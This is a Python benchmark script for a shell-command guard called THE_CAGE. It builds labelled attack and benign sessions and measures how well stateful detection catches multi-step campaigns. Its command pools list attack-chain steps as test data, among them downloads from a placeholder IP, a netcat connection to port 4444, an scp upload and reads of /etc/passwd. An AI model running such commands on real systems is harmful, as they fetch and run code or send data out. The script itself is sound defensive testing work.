#!/usr/bin/env python3
"""
Stateful, multi-step session benchmark for THE_CAGE.

Per-command benchmarks cannot tell whether a guard notices a *campaign*: a sequence in which every
single command looks ordinary. This script generates labelled sessions, replays them through the
real decision path (`the_cage --inspect-sessions`: policy, kill-chain FSM, threat ledger, simulated
clock) and scores them at SESSION level.

Session kinds
  attack:  full-chain, partial-chain, noisy (benign commands interleaved), obfuscated (steps
           rewritten by bench/obfuscate.py), slow-and-low (gaps longer than the 30 s FSM window),
           session-hop (the chain is split across several session ids)
  benign:  dev, admin, debug, install (curl; chmod +x; ./install.sh - a deliberate look-alike of
           staging->exec), build-and-run (gcc; ./a.out - another look-alike)

Every attack step is chosen so that it is NOT denied by the signature rules on its own; this
isolates what the stateful layer adds. (The generator checks that with the binary and drops steps
that are denied alone, so the claim is verified, not assumed.)

Metrics (session level; 95% bootstrap CIs resampling sessions)
  detected    any command of the session denied
  prevented   a deny at or before the first EXEC_EXFIL-class step (the payload never runs)
  FP rate     benign sessions with any deny
  lead        number of attack steps executed before the first deny (lower is better)

Configurations compared: stateless (--no-fsm) vs stateful (default).

Usage: python3 -I bench/session_bench.py --binary ./the_cage --rules rules --seed 1 --out bench/results
Stdlib only, deterministic for a given seed.
"""

import argparse
import csv
import json
import os
import random
import subprocess
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import obfuscate  # noqa: E402  (same directory)

RECON = ["whoami", "id", "uname -a", "ps aux", "printenv HOME", "env"]
DISC = ["find / -name '*.conf'", "ls /etc", "cat /etc/passwd", "netstat -tulpn", "ss -tlnp", "find /home -name '*.txt'"]
STAGE = ["curl -o /tmp/p http://203.0.113.9/p", "wget http://203.0.113.9/p", "chmod +x p", "base64 -d p.b64",
         "gcc -o p p.c", "mkfifo /tmp/f", "chmod 755 p"]
EXEC = ["./p", "/tmp/p", "nc 203.0.113.9 4444", "python3 p.py", "bash p.sh", "scp p.tgz u@203.0.113.9:"]
NOISE = ["ls", "pwd", "git status", "date", "echo done", "cat README.md", "head -n 5 notes.txt", "wc -l data.csv"]

BENIGN_FLOWS = {
    "dev":   [["git status", "git diff", "make", "ls", "cat README.md", "git log"],
              ["ls", "grep -rn TODO src", "make -j4", "git status", "pwd"]],
    "admin": [["whoami", "uname -a", "ps aux", "df -h", "uptime"],
              ["id", "ps aux", "ls /etc", "date"]],
    "debug": [["ps aux", "netstat -tulpn", "ss -tlnp", "cat log.txt", "tail -f log.txt"],
              ["whoami", "ss -tlnp", "ls", "python3 script.py"]],
    "install": [["curl -o install.sh https://example.com/install.sh", "chmod +x install.sh", "ls", "./install.sh"],
                ["wget https://example.com/tool.tgz", "tar xzf tool.tgz", "chmod +x tool/run", "./tool/run --help"]],
    "build": [["gcc -o a.out main.c", "./a.out", "ls", "./a.out --test"],
              ["make", "./build/app --version", "git status"]],
}


def esc(cmd):
    return json.dumps(cmd, ensure_ascii=True)[1:-1]


def is_exec(cmd):
    c = cmd.replace("'", "").replace('"', "").replace("\\", "")
    w = c.split()
    first = w[0].rsplit("/", 1)[-1] if w else ""
    return c.startswith(("./", "/tmp/")) or first in ("nc", "python3", "bash", "scp")


def run_sessions(binary, rules, rows, extra):
    """rows: list of (session, t, cmd). Returns the JSON verdict per row."""
    text = "".join("%s\t%d\t%s\n" % (s, t, esc(c)) for s, t, c in rows)
    p = subprocess.run([binary, "--rules", rules, "--inspect-sessions", "-"] + extra, input=text,
                       capture_output=True, text=True, check=True)
    out = [json.loads(x) for x in p.stdout.splitlines()]
    if len(out) != len(rows):
        raise SystemExit("verdict count mismatch: %d vs %d" % (len(out), len(rows)))
    return out


def alone_ok(binary, rules, pools):
    """Drop pool commands that are denied on their own (one command per fresh session)."""
    flat = sorted({c for pool in pools for c in pool})
    rows = [("probe%d" % i, 0, c) for i, c in enumerate(flat)]
    res = run_sessions(binary, rules, rows, ["--no-fsm"])
    bad = {c for c, r in zip(flat, res) if r["deny"]}
    return [[c for c in pool if c not in bad] for pool in pools], sorted(bad)


def gen(seed, per_kind, pools):
    recon, disc, stage, ex, noise = pools
    r = random.Random(seed)
    sessions = []
    n = 0

    def chain(kinds):
        return [r.choice({"R": recon, "D": disc, "S": stage, "X": ex}[k]) for k in kinds]

    def mk(kind, label, cmds, gap, spread=1):
        nonlocal n
        n += 1
        base = "s%04d" % n
        t, steps = r.randrange(0, 5), []
        for i, (c, atk) in enumerate(cmds):
            sess = base if spread == 1 else "%s-%d" % (base, i % spread)
            steps.append((sess, t, c, atk))
            t += r.randint(*gap)
        sessions.append({"id": base, "label": label, "kind": kind, "steps": steps})

    for _ in range(per_kind):
        mk("attack/full-chain", 1, [(c, True) for c in chain("RDSX")], (1, 6))
        mk("attack/partial-chain", 1, [(c, True) for c in chain(r.choice(["RSX", "DSX", "RDX", "SX"]))], (1, 6))
        noisy = []
        for c in chain("RDSX"):
            for _ in range(r.randint(0, 2)):
                noisy.append((r.choice(noise), False))
            noisy.append((c, True))
        mk("attack/noisy", 1, noisy, (1, 4))
        obf = [(obfuscate.TECHNIQUES[r.choice(["quotes", "empty", "wrapper", "chain"])](c, r), True)
               for c in chain("RDSX")]
        mk("attack/obfuscated", 1, obf, (1, 6))
        mk("attack/slow-and-low", 1, [(c, True) for c in chain("RDSX")], (31, 90))
        mk("attack/local-build-after-recon", 1, [(c, True) for c in
           [r.choice(recon), r.choice(disc), "gcc -o p p.c", "./p"]], (1, 6))
        mk("attack/local-build-only", 1, [(c, True) for c in ["gcc -o p p.c", "./p"]], (1, 6))
        mk("attack/session-hop", 1, [(c, True) for c in chain("RDSX")], (1, 6), spread=4)
        for kind, flows in BENIGN_FLOWS.items():
            mk("benign/" + kind, 0, [(c, False) for c in r.choice(flows)], (1, 20))
    return sessions


def evaluate(binary, rules, sessions, extra):
    """One time-ordered stream, so sessions interleave as concurrent clients would."""
    rows = []
    for si, s in enumerate(sessions):
        for ci, (sess, t, c, atk) in enumerate(s["steps"]):
            rows.append((t, si, ci, "%s/%d" % (sess, si), c))
    rows.sort()
    res = run_sessions(binary, rules, [(sid, t, c) for t, _, _, sid, c in rows], extra)
    per = {}
    for (t, si, ci, sid, c), v in zip(rows, res):
        per.setdefault(si, {})[ci] = v["deny"]
    out = []
    for si, s in enumerate(sessions):
        denies = per[si]
        first_deny = min((ci for ci, d in denies.items() if d), default=None)
        atk_idx = [i for i, st in enumerate(s["steps"]) if st[3]]
        exec_idx = [i for i in atk_idx if is_exec(s["steps"][i][2])]
        first_exec = exec_idx[0] if exec_idx else (atk_idx[-1] if atk_idx else None)
        out.append({"detected": first_deny is not None,
                    "prevented": first_deny is not None and (first_exec is None or first_deny <= first_exec),
                    "lead": sum(1 for i in atk_idx if first_deny is None or i < first_deny)})
    return out


def boot_ci(vals, r, n=2000):
    m = sum(vals) / len(vals)
    bs = sorted(sum(r.choice(vals) for _ in vals) / len(vals) for _ in range(n))
    return m, bs[int(0.025 * n)], bs[int(0.975 * n) - 1]


def mcnemar(a, b):
    """Exact two-sided McNemar on paired booleans: (only-b, only-a, p)."""
    from math import comb
    n01 = sum(1 for x, y in zip(a, b) if (not x) and y)
    n10 = sum(1 for x, y in zip(a, b) if x and not y)
    n = n01 + n10
    if n == 0:
        return n01, n10, 1.0
    k = min(n01, n10)
    return n01, n10, min(1.0, 2 * sum(comb(n, i) for i in range(k + 1)) / 2 ** n)


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--binary", default="./the_cage")
    ap.add_argument("--rules", default="rules")
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--per-kind", type=int, default=40, help="sessions per kind")
    ap.add_argument("--out", default="bench/results")
    a = ap.parse_args()

    pools, dropped = alone_ok(a.binary, a.rules, [RECON, DISC, STAGE, EXEC, NOISE])
    sessions = gen(a.seed, a.per_kind, pools)
    full = evaluate(a.binary, a.rules, sessions, [])
    stateless = evaluate(a.binary, a.rules, sessions, ["--no-fsm"])
    noprov = evaluate(a.binary, a.rules, sessions, ["--no-provenance"])
    r = random.Random(a.seed + 99)
    os.makedirs(a.out, exist_ok=True)

    natt = sum(s["label"] for s in sessions)
    lines = ["# Session-level benchmark (stateless vs stateful)", "",
             "%d sessions (%d attack, %d benign), seed %d. Attack steps were verified to be allowed on their own; "
             "commands dropped from the pools because a rule denies them alone: %s." % (
                 len(sessions), natt, len(sessions) - natt, a.seed, ", ".join(dropped) or "none"), "",
             "| kind | n | stateless | FSM only (no provenance) | FSM + provenance | prevented (with provenance) | lead (steps) |",
             "|---|---|---|---|---|---|---|"]
    rows_csv = []
    for k in sorted({s["kind"] for s in sessions}):
        idx = [i for i, s in enumerate(sessions) if s["kind"] == k]
        att = sessions[idx[0]]["label"] == 1
        det0 = [1.0 if stateless[i]["detected"] else 0.0 for i in idx]
        det1 = [1.0 if full[i]["detected"] else 0.0 for i in idx]
        det2 = [1.0 if noprov[i]["detected"] else 0.0 for i in idx]
        pre1 = [1.0 if full[i]["prevented"] else 0.0 for i in idx]
        lead = [float(full[i]["lead"]) for i in idx]

        def f(v):
            return "%.1f%% [%.1f, %.1f]" % tuple(100 * x for x in boot_ci(v, r))
        lines.append("| %s | %d | %s | %s | %s | %s | %s |" % (
            k, len(idx), f(det0), f(det2), f(det1), f(pre1) if att else "-",
            "%.2f" % (sum(lead) / len(lead)) if att else "-"))
        rows_csv.append([k, len(idx), sum(det0) / len(idx), sum(det2) / len(idx), sum(det1) / len(idx), sum(pre1) / len(idx),
                         sum(lead) / len(lead)])
    ai = [i for i, s in enumerate(sessions) if s["label"] == 1]
    bi = [i for i, s in enumerate(sessions) if s["label"] == 0]
    n01, n10, p = mcnemar([stateless[i]["detected"] for i in ai], [full[i]["detected"] for i in ai])
    lines += ["",
              "All attack sessions: stateless %.1f%% vs stateful %.1f%% detected (exact McNemar: %d sessions only the "
              "stateful run catches, %d only the stateless run, p = %.3g)." % (
                  100 * sum(stateless[i]["detected"] for i in ai) / len(ai),
                  100 * sum(full[i]["detected"] for i in ai) / len(ai), n01, n10, p),
              "Benign sessions denied: stateless %d/%d, FSM without provenance %d/%d, FSM with provenance %d/%d." % (
                  sum(stateless[i]["detected"] for i in bi), len(bi), sum(noprov[i]["detected"] for i in bi), len(bi),
                  sum(full[i]["detected"] for i in bi), len(bi)),
              "",
              "`slow-and-low` and `session-hop` are the stateful layer's known limits (the 30 s phase window and the "
              "per-session ledger); `local-build-only` is the price of provenance (compiling and running a payload "
              "with no prior reconnaissance looks like an ordinary build). They are reported, not hidden.", ""]
    with open(os.path.join(a.out, "session_benchmark.md"), "w") as fh:
        fh.write("\n".join(lines))
    with open(os.path.join(a.out, "session_benchmark.csv"), "w", newline="") as fh:
        w = csv.writer(fh)
        w.writerow(["kind", "n", "stateless_detected", "fsm_only_detected", "stateful_detected", "stateful_prevented", "stateful_lead_mean"])
        w.writerows(rows_csv)
    print("\n".join(lines))


if __name__ == "__main__":
    main()
